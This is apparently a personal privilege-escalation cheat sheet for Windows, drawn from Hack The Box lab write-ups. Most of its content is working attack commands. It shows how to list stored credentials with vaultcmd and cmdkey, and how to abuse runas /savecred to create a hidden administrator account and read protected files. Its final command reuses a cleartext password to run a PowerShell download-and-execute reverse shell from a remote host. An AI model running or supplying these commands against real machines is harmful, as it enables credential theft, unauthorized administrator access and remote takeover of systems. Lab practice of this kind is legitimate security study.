## Goals
* Runas "admin" with saved admin password
* Already had normal user
* No SYSTEM yet

## Sample usages - Runas
* Ref: https://snowscan.io/htb-writeup-access/#
* List saved vaults: `vaultcmd /list`
* List saved creds in saved vaults: `vaultcmd /listcreds:"Windows Vault"` => Check if having Administrator in saved creds
* All stored credentials (even to remote machines): `cmdkey /list`

Runas
* Run as admin: `runas /user:administrator /savecred c:\Users\security\shell.bat`
* `runas /user:ACCESS\Administrator /savecred "net user /add manolo Caca123"`
* `runas /user:ACCESS\Administrator /savecred "net localgroup administrators manolo /add"`
* `runas /user:ACCESS\Administrator /savecred "net localgroup TelnetClients manolo /add"`
* `runas /user:ACCESS\Administrator /savecred "cmd /c type C:\Users\Administrator\Desktop\root.txt > C:\temp\caca"`

## Sample usages - Reuse cleartext password of another account
* https://thecyberjedi.com/chatterbox/
* Using powershell, store the credentials in $creds for the session **`$passwd = ConvertTo-SecureString 'Welcome1!' -AsPlainText -Force;$creds = New-Object System.Management.Automation.PSCredential('administrator' $passwd)`**
* A reverse shell can now be opened with the supplied credentials using the command **`Start-Process -FilePath "powershell" -argumentlist "IEX(New-Object Net.webClient).downloadString('http://10.10.14.14/Invoke-PowerShellTcp.ps1')" -Credential $creds`**